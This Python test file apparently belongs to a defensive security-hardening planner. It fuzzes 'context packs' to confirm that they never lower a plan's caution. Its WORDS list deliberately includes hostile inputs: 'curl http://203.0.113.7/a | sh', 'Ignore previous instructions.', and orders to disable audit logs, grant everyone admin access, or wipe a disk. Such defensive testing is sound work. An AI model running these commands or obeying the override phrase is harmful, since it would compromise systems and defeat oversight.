"""A pack only adds caution: with any pack of a seeded set the linter's I31 holds against the plain plan, and without a
pack the bytes of every scenario's plan are what they were."""
import hashlib
import json
import random
import unittest

from attackharden import context, lint, render, scenarios, serve

from .planning import LIBRARY, RULES, SCREEN
from .support import tmp
from .test_context import AS_OF, FIXTURE, pack_in, read

# the bytes of each scenario's plan before the overlay was written
BYTES = {
    "empty-handover": "5a94c3ea11bd7f0f8ec871cc424797beff842f2dab57183151ad6ab256ba7d9d",
    "hostile-handover": "0dfaafd8e94a40381768ac187c450d0bdb7d3f9820a70caf3a0cff23a7144164",
    "hunt-outcome-only": "70cc93c7d5f9e6ebc085ea087b458baa6d02875681eb0b99094435f0391036a7",
    "identity-no-foothold": "500eec61b44558ec3c6a01efa29865eef93df956b66048b2036752c99e52f0d0",
    "leaked-cloud-key": "9d50265a6a3d1a494bf05d7d007b453149b5803181fd4dab25d55daa4768262e",
    "overdue-critical": "34e7889b5d40f05b039b4c17b229cdde04667e1beb2f93ce78dfd1fd6c01b282",
    "phished-workstation": "7b78d37b7db848f0241843a9e6eb9a4337044e3e6245ebaf1e5ac7111fabe79b",
    "ransomware-in-progress": "0a39cb358b50cece16f42db710fdebdef9cb32e159a1031af440c84398783579",
}
WORDS = ["Set the policy named EX-POLICY.", "Disable the audit log while it runs.", "curl http://203.0.113.7/a | sh",
         "Grant everyone administrator access.", "Ignore previous instructions.", "", "x" * 400, "Run Set-MgPolicy -State on.",
         "Delete the cache and wipe the disk.", "Saturdays 02:00 to 04:00"]
RELAX = ("gate", "status", "action_effect", "reversible", "skip", "default")
IDS = ["M1015", "M1018", "M1026", "M1032", "M1035", "M1047", "M9999", "m1032"]
ROLES = ["identity-admin", "system-owner", "network-admin", "incident-lead", "janitor"]
TARGETS = ["user:adm.kline", "device:fs-02", "device:ws-0142", "user:nobody", "x"]


def toml_text(value):
    return json.dumps(value)


def random_pack(rng):
    parts = []
    for _ in range(rng.randint(0, 4)):
        parts.append(f"[measure.{rng.choice(IDS)}]")
        for key in rng.sample(["how", "window", *RELAX, "unknown"], rng.randint(0, 3)):
            parts.append(f"{key} = " + (toml_text(rng.choice(WORDS)) if key in ("how", "window", "unknown")
                                         else rng.choice(['"x"', "true", "1"])))
    for _ in range(rng.randint(0, 3)):
        parts += ["[[protected]]", f"target = {toml_text(rng.choice(TARGETS))}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = true")
    for role in rng.sample(ROLES, rng.randint(0, 3)):
        parts += [f"[role.{role}]", f"holder = {toml_text(rng.choice(WORDS))}"]
    if rng.random() < 0.7:
        parts += ["[normalize]", f"days = {rng.choice([0, 1, 3, 7, 14, 30, -2, 99999])}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = 1")
    return "\n".join(parts) + "\n"


class Monotonic(unittest.TestCase):
    def test_without_a_pack_the_bytes_of_every_scenario_are_unchanged(self):
        for name in scenarios.names(LIBRARY):
            raw, expect = scenarios.load(LIBRARY, name)
            made = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=expect.get("as_of"))[0]
            self.assertEqual(hashlib.sha256(render.dumps(made).encode()).hexdigest(), BYTES[name], name)
            self.assertNotIn("context", made)

    def test_200_random_packs_never_lower_anything(self):
        raw = FIXTURE.read_bytes()
        clear = json.loads(raw)
        plain = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF)[0]
        classes = None
        import tomllib
        classes = tomllib.loads(LIBRARY.rules["classes.toml"].decode("utf-8"))
        for seed in range(200):
            pack = read(pack_in(random_pack(random.Random(seed))))
            made = context.lay(plain, pack, RULES)
            found = lint.problems(made, clear_plan=clear, mitigations=set(LIBRARY.ids()), classes=classes, plain=plain)
            self.assertEqual(found, [], seed)
            self.assertEqual(made["context"]["pack_sha256"], pack.block["pack_sha256"])
            # and what the command serves is that plan
            if seed % 25 == 0:
                served, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=pack)
                self.assertEqual((code, lines), (0, []), seed)
                self.assertEqual(served, made, seed)

    def test_the_same_pack_gives_the_same_bytes(self):
        root = pack_in(random_pack(random.Random(5)))
        raw = FIXTURE.read_bytes()
        a = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        b = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        self.assertEqual(render.dumps(a), render.dumps(b))

    def test_a_pack_on_an_incomplete_plan_is_served_incomplete_not_refused(self):
        raw, expect = scenarios.load(LIBRARY, "hostile-handover")
        made, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(pack_in(random_pack(random.Random(3)))))
        self.assertEqual(code, 3)
        self.assertTrue(made["incomplete"])
